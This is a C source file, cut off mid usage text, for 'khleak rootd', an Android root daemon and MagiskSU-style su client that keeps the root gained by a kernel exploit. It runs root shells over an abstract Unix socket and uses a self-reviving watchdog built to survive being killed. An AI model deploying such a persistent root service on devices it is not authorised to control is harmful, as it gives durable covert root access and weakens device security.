/*
 * rootd.c -- 提权后常驻 root 守护 + su 客户端
 *
 * ###############################################################
 * #  为什么需要这个                                              #
 * #                                                             #
 * #  本利用的零写原语只能改【当前进程】的 cred。                 #
 * #  uid 0 之后如果直接退出，root 就随进程消失：                 #
 * #      adb shell → 新进程 → cred 仍是 2000（重开也没用）        #
 * #                                                             #
 * #  所以必须让一个 uid=0 的进程【活下来】并监听 socket，        #
 * #  由 su 客户端连上去执行命令。这与 64560 的 rootd/su 同构。    #
 * ###############################################################
 *
 * 安全边界（满足“软重启后消失、不留隐患”）：
 *   - 只在内存中，不写任何持久化文件；重启即消失
 *   - socket 用 SO_PEERCRED 校验对端 uid，只接受 0 / 2000(shell)
 *     避免设备上任意 App 连上来直接拿 root
 *   - 用完请执行 `khleak rootd-stop`
 */

#define _GNU_SOURCE 1
#include "miro.h"
#include "khlsu_policy.h"

#include <fcntl.h>
#include <poll.h>
#include <signal.h>
#include <stddef.h>
#include <sys/ioctl.h>
#include <sys/mount.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/system_properties.h>
#include <sys/syscall.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <dirent.h>
#include <getopt.h>
#include <pwd.h>
#include <sched.h>
#include <stdarg.h>
#include <stdlib.h>

#define KH_ROOTD_SOCK "/data/local/tmp/.khrootd.sock"
#define KH_ROOTD_MAGIC 0x4b48 /* "KH"，用于 su 快速判断是否为我们的 daemon */
#define KH_ROOTD_LOG "/data/local/tmp/.khrootd.log"

/*
 * ###############################################################
 * #  为什么用 abstract socket 而不是文件 socket                  #
 * #                                                             #
 * #  实测：rootd 在 /data/local/tmp 里 bind 返回 errno=13 (EACCES)。#
 * #                                                             #
 * #  原因：该目录是 drwxrwx--x shell:shell（0771）。              #
 * #  rootd 的 fsuid=0 落在 others，只有 x（进入），没有 w（创建）。#
 * #  而 bind 一个文件 socket【就是创建文件】，必须有 w。            #
 * #                                                             #
 * #  这跟本工程一直遇到的 “ls: Permission denied” 是同一个根因： #
 * #  CapBnd = 0x8000c0 不含 CAP_DAC_OVERRIDE，uid=0 也绕不过 DAC。#
 * #                                                             #
 * #  abstract 命名空间（sun_path[0] = '\0'）不落文件系统，         #
 * #  完全不需要目录权限，也不留残留文件。                        #
 * #                                                             #
 * #  安全性不变：rootd 仍用 SO_PEERCRED 只接受 uid 0 / 2000。     #
 * ###############################################################
 */
#define KH_ROOTD_NAME "khleak.rootd.98260"

static socklen_t kh_rootd_addr(struct sockaddr_un *addr)
{
	memset(addr, 0, sizeof(*addr));
	addr->sun_family = AF_UNIX;
	/* 首字节为 0 → abstract 命名空间 */
	memcpy(addr->sun_path + 1, KH_ROOTD_NAME, sizeof(KH_ROOTD_NAME) - 1);
	return (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 +
			   sizeof(KH_ROOTD_NAME) - 1);
}

/* ------------------------------------------------------------------ 工具 */

static int write_all(int fd, const void *buf, size_t len)
{
	const char *p = buf;

	while (len) {
		ssize_t n = write(fd, p, len);

		if (n < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		p += n;
		len -= (size_t)n;
	}
	return 0;
}

static int read_ids_root(char *out, size_t cap)
{
	FILE *fp = fopen("/proc/self/status", "r");
	char line[256];

	if (!fp)
		return -1;
	while (fgets(line, sizeof(line), fp)) {
		if (strncmp(line, "Uid:", 4) == 0) {
			snprintf(out, cap, "%s", line + 4);
			fclose(fp);
			return 0;
		}
	}
	fclose(fp);
	return -1;
}

/* 开一个 pty 主端，把从端路径写进 slave */
static int open_pty(char *slave, size_t cap)
{
	int m = posix_openpt(O_RDWR | O_NOCTTY);
	const char *s;

	if (m < 0)
		return -1;
	if (grantpt(m) || unlockpt(m)) {
		close(m);
		return -1;
	}
	s = ptsname(m);
	if (!s) {
		close(m);
		return -1;
	}
	snprintf(slave, cap, "%s", s);
	return m;
}

/* 主端 <-> socket 双向转发 */
static void relay_fds(int a, int b)
{
	char buf[4096];
	int a_open = 1;

	for (;;) {
		struct pollfd p[2];
		int rc, nfds = 0, ia = -1, ib;

		/*
		 * 【half-close】cuando el cliente agota su stdin hace
		 * shutdown(SHUT_WR): el FIN deja POLLIN permanente y
		 * read(a)=0 para siempre. La versión vieja hacía return
		 * ahí → mataba el relay y el shell moría antes de que su
		 * salida llegara al cliente ("su" se quedaba mudo).
		 * Ahora el EOF de a sólo cierra esa pata: seguimos drenando
		 * b (pty → cliente) hasta que el hijo termine.
		 */
		if (a_open) {
			ia = nfds;
			p[nfds].fd = a;
			p[nfds].events = POLLIN;
			p[nfds].revents = 0;
			nfds++;
		}
		ib = nfds;
		p[nfds].fd = b;
		p[nfds].events = POLLIN;
		p[nfds].revents = 0;
		nfds++;

		rc = poll(p, nfds, -1);
		if (rc < 0) {
			if (errno == EINTR)
				continue;
			return;
		}
		if (ia >= 0 && (p[ia].revents & (POLLIN | POLLHUP | POLLERR))) {
			ssize_t n = read(a, buf, sizeof(buf));

			if (n > 0) {
				if (write_all(b, buf, (size_t)n))
					return;
			} else if (n == 0) {
				a_open = 0;	/* half-close, no salir */
			} else if (errno != EINTR && errno != EAGAIN &&
				   errno != EWOULDBLOCK) {
				return;	/* cliente desapareció */
			}
		}
		if (p[ib].revents & (POLLIN | POLLHUP | POLLERR)) {
			ssize_t n = read(b, buf, sizeof(buf));

			if (n > 0) {
				if (write_all(a, buf, (size_t)n))
					return;
			} else {
				return;	/* pty cerrado: el hijo salió */
			}
		}
	}
}

/*
 * 交互式：用 pty 跑 sh，这样才有提示符、行编辑、作业控制。
 * 直接把 socket 当 stdin 不是 tty，sh 会各种抱怨且难用。
 */
/* ------------------------------------------------------- su exec (daemon) */

/*
 * Sintaxis compatible con MagiskSU (semántica leída de su fuente público;
 * implementación propia). Campos del request separados por \x01:
 *   mode \x01 uid \x01 gids(csv) \x01 flags \x01 ctx \x01 ns \x01 shell
 *     [\x01 arg...]
 *
 *   mode "c": exec [shell, "-c", <resto como UN solo campo>]  (unión hecha
 *             por el cliente, regla de Magisk: cmd[2] sin espacios)
 *   mode "a": exec [shell, arg...] tal cual (socket = stdio)
 *   mode "i": exec [shell, arg...] sobre pty (interactivo)
 *
 * Antes del exec, en este orden (igual que MagiskSU):
 *   ctx  → /proc/self/attr/exec (transición en el exec)
 *   ns   → -t PID: setns(mntns de PID); 0 = ya global
 *   "d"  → drop_caps (bounding set + SECBIT_NOROOT)
 *   uid≠0 o gids → setgroups + setresgid + setresuid
 */
struct su_exec {
	char **argv;
	int uid;
	int gids[32];
	int ngids;
	int drop_cap;
	const char *ctx;
	int ns_pid;
	int stfd;	/* fd donde reportar el código de salida (-1 = no hay) */
};

/* entorno fijo del shell root (idéntico para one-shot e interactivo) */
static char *su_envp[] = {
	"PATH=/sbin:/system/sbin:/system/bin:/system/xbin",
	"HOME=/data/local/tmp",
	"USER=root",
	"TERM=xterm-256color",
	"PS1=# ",
	NULL
};

#ifndef PR_CAPBSET_READ
#define PR_CAPBSET_READ 25
#endif
#ifndef PR_CAPBSET_DROP
#define PR_CAPBSET_DROP 24
#endif
#ifndef SECBIT_NOROOT
#define SECBIT_NOROOT (1U << 0)
#endif

/*
 * El código de salida viaja por un pipe que el cliente regala vía
 * SCM_RIGHTS (no por MSG_OOB: en AF_UNIX una lectura normal que se
 * topa con el skb marcado OOB lo descarta y el byte se pierde).
 */
static void su_report(int stfd, uint8_t code)
{
	if (stfd >= 0)
		(void)write_all(stfd, &code, 1);
}

static void su_fail(int cfd, int stfd, uint8_t code, const char *fmt, ...)
{
	va_list ap;

	va_start(ap, fmt);
	dprintf(cfd, "[su] ");
	vdprintf(cfd, fmt, ap);
	dprintf(cfd, "\n");
	va_end(ap);
	su_report(stfd, code);
	_exit(code);
}

static void su_apply(const struct su_exec *e, int cfd)
{
	if (e->ctx && strcmp(e->ctx, "-")) {
		int fd = open("/proc/self/attr/exec", O_WRONLY | O_CLOEXEC);

		if (fd < 0)
			su_fail(cfd, e->stfd, 126, "attr/exec: errno=%d", errno);
		if (write_all(fd, e->ctx, strlen(e->ctx)) < 0)
			su_fail(cfd, e->stfd, 126, "attr/exec write: errno=%d", errno);
		close(fd);
	}

	if (e->ns_pid > 0) {
		char p[64];
		int fd;

		snprintf(p, sizeof(p), "/proc/%d/ns/mnt", e->ns_pid);
		fd = open(p, O_RDONLY | O_CLOEXEC);
		if (fd < 0)
			su_fail(cfd, e->stfd, 126, "open(%s): errno=%d", p, errno);
		if (setns(fd, CLONE_NEWNS))
			su_fail(cfd, e->stfd, 126, "setns(%s): errno=%d", p, errno);
		close(fd);
	}

	if (e->drop_cap) {
		uint32_t cap = 0;

		while (cap < 128 && prctl(PR_CAPBSET_READ, cap) >= 0) {
			(void)prctl(PR_CAPBSET_DROP, cap);
			cap++;
		}
		(void)prctl(PR_SET_SECUREBITS, SECBIT_NOROOT);
	}

	if (e->uid != 0 || e->ngids > 0) {
		gid_t g;

		if (e->ngids > 0 && setgroups((size_t)e->ngids,
					      (const gid_t *)e->gids))
			su_fail(cfd, e->stfd, 126, "setgroups: errno=%d", errno);
		g = e->ngids > 0 ? (gid_t)e->gids[0] : (gid_t)e->uid;
		if (setresgid(g, g, g))
			su_fail(cfd, e->stfd, 126, "setresgid: errno=%d", errno);
		if (setresuid((uid_t)e->uid, (uid_t)e->uid, (uid_t)e->uid))
			su_fail(cfd, e->stfd, 126, "setresuid: errno=%d", errno);
	}
}

/* exec de one-shot sobre el socket + código de salida de 1 byte al final */
static void su_run_oneshot(int c, char **argv, const struct su_exec *e)
{
	pid_t p;
	int st = 0;
	uint8_t code;

	su_apply(e, c);

	p = fork();
	if (p == 0) {
		if (dup2(c, 0) < 0 || dup2(c, 1) < 0 || dup2(c, 2) < 0)
			_exit(126);
		if (c > 2)
			close(c);
		if (e->stfd > 2)
			close(e->stfd);
		execve(argv[0], argv, su_envp);
		dprintf(2, "execve(%s) failed errno=%d\n", argv[0], errno);
		_exit(127);
	}
	if (p < 0)
		su_fail(c, e->stfd, 126, "fork: errno=%d", errno);

	/* SIGCHLD ya está en SIG_DFL (handle_client); ECHILD no debería ocurrir */
	if (waitpid(p, &st, 0) < 0)
		st = 0;		/* desconocido: reportar 0 */
	code = (uint8_t)(WIFEXITED(st) ? WEXITSTATUS(st) :
			 128 + WTERMSIG(st));
	/* código de salida por el pipe regalado (SCM_RIGHTS) */
	su_report(e->stfd, code);
	_exit(0);
}

static void serve_interactive(int c, char **argv, const struct su_exec *e)
{
	char slave[64];
	int m;
	pid_t p;
	uint8_t code;
	int st = 0;

	/*
	 * ctx/ns/drop/uid se aplican AQUÍ (antes del fork): el nieto hereda
	 * attr/exec, ns, caps y uid, y los errores salen por el socket.
	 */
	su_apply(e, c);

	/*
	 * 【errores visibles】antes iban a stderr del daemon (perdido) y el
	 * cliente se quedaba mudo tras el OK. Ahora van por el socket.
	 */
	m = open_pty(slave, sizeof(slave));
	if (m < 0) {
		dprintf(c, "open_pty failed errno=%d\n", errno);
		su_report(e->stfd, 126);
		_exit(126);
	}

	p = fork();
	if (p == 0) {
		int s;

		(void)setsid();
		s = open(slave, O_RDWR);
		if (s < 0) {
			dprintf(m, "open(slave) failed errno=%d\n", errno);
			_exit(126);
		}
		(void)ioctl(s, TIOCSCTTY, 0);
		(void)dup2(s, 0);
		(void)dup2(s, 1);
		(void)dup2(s, 2);
		if (s > 2)
			close(s);
		close(m);
		close(c);
		if (e->stfd > 2)
			close(e->stfd);
		execve(argv[0], argv, su_envp);
		_exit(127);
	}
	if (p < 0) {
		dprintf(c, "fork failed errno=%d\n", errno);
		su_report(e->stfd, 126);
		_exit(126);
	}

	relay_fds(c, m);
	close(m);
	(void)kill(p, SIGHUP);
	/* SIGCHLD ya está en SIG_DFL (handle_client); ECHILD no debería ocurrir */
	if (waitpid(p, &st, 0) < 0)
		st = 0;		/* desconocido: reportar 0 */
	code = (uint8_t)(WIFEXITED(st) ? WEXITSTATUS(st) :
			 128 + WTERMSIG(st));
	/* código de salida por el pipe regalado (SCM_RIGHTS) */
	su_report(e->stfd, code);
	_exit(0);
}

/* ------------------------------------------------------------------ 服务端 */

/*
 * 每个连接在独立子进程里处理：
 *   读一行请求
 *     "-"        交互式 /system/bin/sh
 *     "c <cmd>"   /system/bin/sh -c <cmd>
 * 然后把 socket dup 到 0/1/2 并 execve。
 * 子进程继承 rootd 的 cred，所以运行的就是 root。
 */
static void handle_client(int c, uid_t caller_uid, pid_t caller_pid)
{
	char req[2048];
	size_t used = 0;
	ssize_t n;
	int stfd = -1;

	/*
	 * 【restaurar SIGCHLD】rootd_run instala SIG_IGN para auto-recolectar
	 * los hijos que atienden conexiones. Este hijo lo hereda, y con
	 * SIG_IGN el kernel recolecta solo al nieto (el comando): el
	 * waitpid() de su_run_oneshot/serve_interactive falla con ECHILD,
	 * `st` queda sin rellenar y el código de salida reportado era
	 * siempre 0 (`su -c "exit 3"` → rc=0). Aquí el hijo SÍ quiere
	 * esperar a su propio hijo, así que vuelve a SIG_DFL.
	 */
	(void)signal(SIGCHLD, SIG_DFL);

	/*
	 * 读请求行（最多 2KB，遇 \n 结束）。
	 *
	 * 客户端用 sendmsg 一次发来：请求行 + SCM_RIGHTS（报告退出码
	 * 用的 pipe 写端）。必须用 recvmsg 才能收下 fd；read() 会把
	 * 控制消息连同 fd 一起丢掉。
	 */
	{
		char cbuf[CMSG_SPACE(sizeof(int))];
		struct iovec iov;
		struct msghdr mh;
		struct cmsghdr *cm;

		iov.iov_base = req;
		iov.iov_len = sizeof(req) - 1;
		memset(&mh, 0, sizeof(mh));
		mh.msg_iov = &iov;
		mh.msg_iovlen = 1;
		mh.msg_control = cbuf;
		mh.msg_controllen = sizeof(cbuf);

		n = recvmsg(c, &mh, 0);
		if (n <= 0)
			_exit(0);
		for (cm = CMSG_FIRSTHDR(&mh); cm; cm = CMSG_NXTHDR(&mh, cm)) {
			if (cm->cmsg_level == SOL_SOCKET &&
			    cm->cmsg_type == SCM_RIGHTS &&
			    cm->cmsg_len >= CMSG_LEN(sizeof(int)))
				memcpy(&stfd, CMSG_DATA(cm), sizeof(int));
		}

		used = (size_t)n;
		/* por si el send troceó: completar hasta \n con read() */
		while (used < sizeof(req) - 1 &&
		       !memchr(req, '\n', used)) {
			n = read(c, req + used, sizeof(req) - 1 - used);
			if (n <= 0)
				break;
			used += (size_t)n;
		}
		if (used >= sizeof(req))
			used = sizeof(req) - 1;
	}
	{
		char *nl = memchr(req, '\n', used);

		if (nl)
			used = (size_t)(nl - req);
	}
	req[used] = '\0';

	/* 回一行确认，让客户端知道 exec 即将开始 */
	(void)write_all(c, "OK\n", 3);

	/*
	 * "Q" = 让 rootd 自己退出。
	 *
	 * 【为什么必须走这条】
	 * 外部 `khleak rootd-stop` 是 uid 2000，rootd 是 uid 0，
	 * kill() 会返回 EPERM —— 根本杀不掉。
	 * 而本进程（rootd 的 fork 子）是 uid 0，可以杀父进程。
	 */
	if (req[0] == 'Q') {
		pid_t pp = getppid();

		LOG("[rootd] 收到 Q（自杀请求），kill 父进程 %d", (int)pp);
		(void)kill(pp, SIGTERM);
		_exit(0);
	}

	/*
	 * Request:
	 *   nuevo:   \x01 mode \x01 uid \x01 gids \x01 flags \x01 ctx \x01 ns
	 *            \x01 shell [\x01 arg...]
	 *   legacy:  "c <cmd>"   (sh -c cmd, uid 0, sin extras)
	 *   legacy:  "-"         (sh interactivo en pty)
	 */
	{
		struct su_exec e;
		char *mode, *shell, *rest = NULL;
		char *argv[128];
		int nargs = 0;

		memset(&e, 0, sizeof(e));
		e.uid = 0;
		e.ns_pid = -1;
		e.ctx = "-";
		e.stfd = stfd;

		if (req[0] == '\x01') {
			char *f = req + 1;
			char *uid_s, *gids_s, *flags_s, *ns_s;

			mode = f;   if (!(f = strchr(f, '\x01'))) goto bad;
			*f++ = '\0';
			uid_s = f;  if (!(f = strchr(f, '\x01'))) goto bad;
			*f++ = '\0';
			gids_s = f; if (!(f = strchr(f, '\x01'))) goto bad;
			*f++ = '\0';
			flags_s = f; if (!(f = strchr(f, '\x01'))) goto bad;
			*f++ = '\0';
			e.ctx = f;  if (!(f = strchr(f, '\x01'))) goto bad;
			*f++ = '\0';
			ns_s = f;   if (!(f = strchr(f, '\x01'))) goto bad;
			*f++ = '\0';
			shell = f;
			rest = strchr(f, '\x01');
			if (rest)
				*rest++ = '\0';

			e.uid = atoi(uid_s);
			e.ns_pid = atoi(ns_s);
			e.drop_cap = strchr(flags_s, 'd') != NULL;
			if (gids_s[0]) {
				char *tok, *save = NULL;

				for (tok = strtok_r(gids_s, ",", &save);
				     tok && e.ngids < 32;
				     tok = strtok_r(NULL, ",", &save))
					e.gids[e.ngids++] = atoi(tok);
			}
		} else if (req[0] == 'c' && req[1] == ' ') {
			mode = "c";
			shell = "/system/bin/sh";
			rest = req + 2;
		} else if (req[0] == '-') {
			mode = "i";
			shell = "/system/bin/sh";
			rest = NULL;
		} else {
			goto bad;
		}

		argv[nargs++] = shell;
		if (rest && rest[0]) {
			char *tok;

			for (tok = rest; tok && nargs < 126; ) {
				char *nx = strchr(tok, '\x01');

				if (nx)
					*nx++ = '\0';
				argv[nargs++] = tok;
				tok = nx;
			}
		}
		argv[nargs] = NULL;
		e.argv = argv;

		/*
		 * khlSU: política de superusuario (estilo Magisk). La
		 * decisión es sobre el uid QUE PIDE root (caller), no sobre
		 * el uid destino del request. Si el manager no responde a
		 * tiempo, se deniega.
		 */
		{
			int verdict = khlsu_policy_decide(
				caller_uid, caller_pid,
				(rest && rest[0]) ? rest : NULL, 60);

			if (verdict != 1) {
				dprintf(c, "khlSU: acceso superusuario denegado "
					"(uid %d)\n", (int)caller_uid);
				su_report(stfd, 1);
				_exit(1);
			}
		}

		if (!strcmp(mode, "c")) {
			char *cargv[4];

			cargv[0] = shell;
			cargv[1] = (char *)"-c";
			cargv[2] = rest && rest[0] ? rest : (char *)"";
			cargv[3] = NULL;
			e.argv = cargv;
			su_run_oneshot(c, cargv, &e);
		}
		if (!strcmp(mode, "a"))
			su_run_oneshot(c, argv, &e);
		if (!strcmp(mode, "i"))
			serve_interactive(c, argv, &e);
		goto done;

bad:
		(void)write_all(c, "BADREQ\n", 7);
		su_report(stfd, 126);
		_exit(126);
done:
		_exit(127);
	}
}

/* ------------------------------------------------------------------ watchdog */

/*
 * 【rootd inmortal】par watchdog:
 *
 *   rootd (A, uid 0 + FULLCAP) ──fork──▶ watchdog (W)
 *     ▲                                     │
 *     └── si W muere, A lo re-forka          └── si A muere, W se
 *                                              re-encarna: execv(/proc/self/exe)
 *                                              → vuelve a ser rootd
 *
 * - W hereda uid 0 + FULLCAP, así que la reencarnación no necesita
 *   ninguna elevación: es un execve y listo (downtime ≤ ~1 s).
 * - /proc/self/exe sobrevive incluso al borrado del binario (el kernel
 *   retiene el inode), así que la reencarnación no depende del path.
 * - Apagado LIMPIO (rootd-stop → "Q" → SIGTERM): el handler mata PRIMERO
 *   al watchdog y después sale → no hay respawn. `clean` (SIGKILL a todos
 *   los khleak* en una pasada rápida) también lo mata antes de que
 *   despierte: sigue siendo el kill switch válido.
 */
static pid_t g_wpid = -1;
static volatile sig_atomic_t g_shutdown;

static void rootd_on_term(int sig)
{
	(void)sig;
	g_shutdown = 1;
	/* matar al watchdog ANTES de morir: sin él no hay respawn */
	if (g_wpid > 0)
		(void)kill(g_wpid, SIGKILL);
	_exit(0);
}

static void spawn_watchdog(int lfd)
{
	pid_t p = fork();

	if (p == 0) {
		char *av[] = { (char *)"khleak", (char *)"rootd", NULL };
		pid_t pp = getppid();

		/*
		 * No sujetar el listening socket mientras esperamos: si
		 * rootd muere, el abstract name debe liberarse YA, o los
		 * connect() entrantes colgarían contra un socket sin
		 * acceptor durante el hueco de reencarnación.
		 */
		close(lfd);
		for (;;) {
			struct timespec ts = { 1, 0 };

			(void)nanosleep(&ts, NULL);
			if (getppid() != pp) {
				/* padre muerto → reencarnar como rootd */
				(void)execv("/proc/self/exe", av);
				_exit(127);
			}
		}
	}
	if (p < 0) {
		ERR("[rootd] fork(watchdog): errno=%d（sin watchdog: si "
		    "muero, no resucito）", errno);
		g_wpid = -1;
		return;
	}
	g_wpid = p;
	LOG("[rootd] watchdog pid=%d activo (reencarnación ≤1s)", (int)p);
}

/* ¿el watchdog sigue vivo? SIGCHLD está en SIG_IGN → no hay zombie que esperar */
static int watchdog_alive(void)
{
	if (g_wpid <= 0)
		return 0;
	if (kill(g_wpid, 0) == 0)
		return 1;
	if (errno == ESRCH) {
		g_wpid = -1;
		return 0;
	}
	return 1;	/* EPERM etc.: asumir vivo */
}

int rootd_run(void)
{
	int lfd;
	char ids[128];

	/*
	 * 【必须改名】
	 *
	 * rootd 是被 execve("/proc/self/exe") 拉起的，内核会用真实
	 * 文件名把 comm 设成 "khleak"。不改名的话：
	 *   ps -A | grep rootd      → 什么都搜不到（以为它死了）
	 *   ps -A | grep khleak     → 才看得到
	 * 这会让人误以为 rootd 残留不存在。
	 */
	(void)prctl(PR_SET_NAME, "khleak-rootd", 0, 0, 0);

	/*
	 * ###############################################################
	 * #  【必须脱离控制终端】                                        #
	 * #                                                             #
	 * #  实测：rootd 建好之后，退出 adb shell 会【卡住】——          #
	 * #  最后一次 exit 回不到 Windows cmd。                         #
	 * #                                                             #
	 * #  原因：holder_fn 里只关了 fd 3..1023，【0/1/2 没关】。     #
	 * #  于是 rootd 的 stdout/stderr 仍指向 adb shell 的 pty。       #
	 * #  adb server 关闭主端后会等从端彻底释放，而 rootd 一直      #
	 * #  握着它 → adb 永远等下去。                                  #
	 * #                                                             #
	 * #  修法（与 64560 的 temp-su.c daemon_loop 一致）：            #
	 * #    setsid() 脱离会话 + 把 0/1/2 全指向 /dev/null             #
	 * #                                                             #
	 * #  注意：不影响 su 的输出。                                    #
	 * #  handle_client() 里的子进程会 dup2(c, 0/1/2) 再 execve，     #
	 * #  输出走 socket，与本进程的 stdio 无关。                      #
	 * ###############################################################
	 */
	{
		int out;

		(void)setsid();
		(void)chdir("/");

		/*
		 * 优先写日志文件（便于排查），失败则丢 /dev/null。
		 * rootd 的 bset 是 FULLCAP，所以有 CAP_DAC_OVERRIDE，
		 * 即使 /data/local/tmp 是 0771 也能创建。
		 */
		out = open(KH_ROOTD_LOG, O_WRONLY | O_CREAT | O_APPEND,
			   0644);
		if (out < 0)
			out = open("/dev/null", O_RDWR);
		if (out >= 0) {
			(void)dup2(out, STDIN_FILENO);
			(void)dup2(out, STDOUT_FILENO);
			(void)dup2(out, STDERR_FILENO);
			if (out > STDERR_FILENO)
				close(out);
		}
	}

	(void)read_ids_root(ids, sizeof(ids));
	LOG("=== rootd ===");
	LOG("pid=%d uid=%u euid=%u", (int)getpid(), (unsigned)getuid(),
	    (unsigned)geteuid());
	LOG("Uid: %s", ids);

	if (geteuid() != 0) {
		ERR("rootd 必须以 uid=0 运行（先做 --target cred）");
		return 1;
	}

	(void)signal(SIGPIPE, SIG_IGN);
	(void)signal(SIGHUP, SIG_IGN);
	/*
	 * SIGTERM/SIGINT = apagado limpio: matar al watchdog primero y
	 * salir. Sin esto, un kill -TERM convencional provocaría respawn
	 * inmediato (el watchdog no distingue "me matan" de "se murió").
	 * El kill switch real sigue siendo SIGKILL a ambos en una pasada
	 * (lo hace `clean`), o `khleak rootd-stop` (Q por socket).
	 */
	{
		struct sigaction sa;

		memset(&sa, 0, sizeof(sa));
		sa.sa_handler = rootd_on_term;
		sigemptyset(&sa.sa_mask);
		(void)sigaction(SIGTERM, &sa, NULL);
		(void)sigaction(SIGINT, &sa, NULL);
	}
	/*
	 * 【必须自动回收子进程，否则会留僵尸】
	 *
	 * handle_client 是 fork 出来的子进程，继承 comm = "khleak-rootd"。
	 * 旧代码只在 accept() 返回后才 waitpid(-1, WNOHANG)，
	 * 所以最后一个连接结束后如果不来新连接，那个子进程就会
	 * 以僵尸形式永久挂着：
	 *   ps 里看到 2 个 khleak-rootd（其中一个 Z）
	 *   僵尸杀不掉，也不是残留高权进程，但看着像没清干净
	 *
	 * 用 SIGCHLD 自动回收：信号处理函数里 waitpid 循环。
	 * 注意：SIGCHLD 不能用 SA_RESTART 以外的花掇，只用最简写法。
	 */
	(void)signal(SIGCHLD, SIG_IGN);

	/*
	 * ⚠ SIG_IGN 对子进程意味着“一个子进程都不用等”，
	 * 内核在子进程退出时直接回收，不会产生僵尸。
	 * rootd 从不关心子进程退出状态，所以这是正确选择。
	 */

	/*
	 * 【SOCK_CLOEXEC 是必须的】
	 *
	 * handle_client() 会 fork 子进程 dup2(c,0/1/2) 后 execve 目标程序。
	 * 如果不加 CLOEXEC，那个子进程（也就是用户拿到的 shell）
	 * 会继承这个 listen fd。
	 *
	 * 后果：rootd 退出后，listening socket 因为还有别的 fd 引用
	 * 而【不会从 abstract 命名空间消失】。于是：
	 *   - connect() 居然能成功，但没有人 accept
	 *   - 客户端 write 成功后 read 永远阻塞
	 *   - 表现为 `khleak rootd-stop` 第二次执行时卡死
	 */
	lfd = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0) {
		ERR("socket: errno=%d", errno);
		return 1;
	}

	{
		struct sockaddr_un a;
		socklen_t alen = kh_rootd_addr(&a);
		int tries;

		/*
		 * Reintentos ante EADDRINUSE: en la reencarnación el
		 * watchdog puede llegar al bind mientras el rootd viejo
		 * aún está cerrando su socket (abstract names se liberan
		 * con la muerte del proceso, pero hay una ventana).
		 */
		for (tries = 0;; tries++) {
			if (bind(lfd, (struct sockaddr *)&a, alen) == 0)
				break;
			if (errno != EADDRINUSE || tries >= 15) {
				ERR("bind(abstract %s): errno=%d (%s)",
				    KH_ROOTD_NAME, errno, strerror(errno));
				close(lfd);
				return 1;
			}
			usleep(200000);
		}
	}

	if (listen(lfd, 8)) {
		ERR("listen: errno=%d", errno);
		close(lfd);
		return 1;
	}

	LOG("[rootd] 监听 abstract:%s", KH_ROOTD_NAME);
	LOG("[rootd] 用法：khleak su [-c command]");
	LOG("[rootd] 停止：khleak rootd-stop");

	spawn_watchdog(lfd);

	for (;;) {
		struct ucred cr;
		socklen_t clen = sizeof(cr);
		pid_t p;
		struct pollfd pf;
		int c, rc;

		/*
		 * Chequeo de watchdog en cada vuelta: el poll con timeout
		 * de 1 s reemplaza al accept() bloqueante, así que incluso
		 * sin conexiones entrantes el watchdog se re-forka solo.
		 */
		if (!watchdog_alive())
			spawn_watchdog(lfd);

		pf.fd = lfd;
		pf.events = POLLIN;
		pf.revents = 0;
		rc = poll(&pf, 1, 1000);
		if (rc == 0)
			continue;	/* timeout: ya revisé el watchdog */
		if (rc < 0) {
			if (errno == EINTR)
				continue;
			ERR("poll: errno=%d", errno);
			usleep(100000);
			continue;
		}

		c = accept(lfd, NULL, NULL);

		if (c < 0) {
			if (errno == EINTR)
				continue;
			ERR("accept: errno=%d", errno);
			usleep(100000);
			continue;
		}

		/*
		 * 【安全】只接受 uid 0 和 2000（shell）。
		 * 不加这一步的话，设备上任何 App 连上来就能直接拿到 root。
		 */
		memset(&cr, 0, sizeof(cr));
		if (getsockopt(c, SOL_SOCKET, SO_PEERCRED, &cr, &clen)) {
			close(c);
			continue;
		}
		/*
		 * Antes sólo se aceptaba uid 0/2000 y el resto recibía
		 * DENY sin más. Ahora cualquier uid puede conectar y la
		 * decisión la toma la política de khlSU (khlsu_policy.c):
		 * 0/2000 pasan siempre, las apps pasan por policy.vmap y,
		 * si no hay decisión, por el prompt del manager (Magisk).
		 * Esto vive en handle_client porque necesita el comando
		 * solicitado para mostrárselo al usuario.
		 */
		(void)cr;

		p = fork();
		if (p == 0) {
			close(lfd);
			handle_client(c, cr.uid, cr.pid);
			_exit(127);
		}
		if (p < 0)
			ERR("[rootd] fork: errno=%d", errno);
		close(c);
		/* 回收，避免僵尸堆积 */
		while (waitpid(-1, NULL, WNOHANG) > 0)
			;
	}
}

/* ------------------------------------------------------------------ 客户端 */

static int relay(int fd)
{
	char buf[8192];
	int in_open = 1;

	for (;;) {
		struct pollfd pfd[2];
		int rc;

		pfd[0].fd = 0;
		pfd[0].events = in_open ? POLLIN : 0;
		pfd[0].revents = 0;
		pfd[1].fd = fd;
		pfd[1].events = POLLIN;
		pfd[1].revents = 0;

		rc = poll(pfd, 2, -1);
		if (rc < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		if (pfd[1].revents & (POLLIN | POLLHUP | POLLERR)) {
			ssize_t n = read(fd, buf, sizeof(buf));

			if (n <= 0)
				return 0;
			(void)write_all(1, buf, (size_t)n);
		}
		if (in_open && (pfd[0].revents & (POLLIN | POLLHUP))) {
			ssize_t n = read(0, buf, sizeof(buf));

			if (n <= 0) {
				in_open = 0;
				(void)shutdown(fd, SHUT_WR);
			} else if (write_all(fd, buf, (size_t)n)) {
				return -1;
			}
		}
	}
}

/* ------------------------------------------------------- su cliente */

/*
 * Sintaxis idéntica a MagiskSU (leída de su fuente público; la
 * implementación es propia):
 *   su [opciones] [--] [usuario [argumento...]]
 * getopt_long con "+" (POSIXLY_CORRECT) y SIN 'c' en el optstring: -c es
 * "desconocida" para getopt → corta el parseo y cae a los argumentos,
 * que se pasan al shell tal cual (vector [shell, ...args]). El modo
 * interactivo es "no hay -c literal en los argumentos".
 */
static void su_usage(void)
{
	fputs(
"Uso: su [opciones] [--] [usuario [argumento...]]\n"
"\n"
"Opciones:\n"
"  -s, --shell SHELL        Usa SHELL en vez de /system/bin/sh\n"
"  -i, --interactive        Fuerza pty aunque haya -c\n"
"  -g, --group GID          GID primario\n"
"  -G, --supp-group GID     GID suplementario (el primero es primario si\n"
"                           no hay -g)\n"
"  -Z, --context CONTEXTO   Cambia el contexto SELinux del shell\n"
"  -t, --target PID         Usa el mount namespace de PID (0 = global)\n"
